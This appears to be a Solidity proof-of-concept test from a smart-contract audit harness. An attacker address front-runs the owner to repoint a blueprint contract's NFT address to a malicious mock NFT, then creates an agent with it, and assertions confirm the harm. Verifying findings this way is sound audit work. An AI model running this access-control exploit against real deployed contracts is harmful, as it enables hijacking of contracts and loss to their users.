// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9011_L10b1b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        MockERC721 maliciousNFT = new MockERC721();
        maliciousNFT.mint(attacker, 1);

        // Attacker front-runs the owner's setNFTContractAddress tx.
        // If onlyOwner is enforced, this reverts and the claimed harm is impossible.
        vm.prank(attacker);
        blueprint.setNFTContractAddress(address(maliciousNFT));

        // Harmful outcome: attacker repointed the NFT contract to their malicious one.
        assertEq(blueprint.nftContractAddress(), address(maliciousNFT), "NFT contract not repointed");

        // Harmful outcome: attacker mints on malicious NFT and creates an agent unwhitelisted.
        vm.prank(attacker);
        blueprint.createAgentWithNFT(projectId, "prop", dummyAddress, "https://app.crestal.network", 1);
    }
}

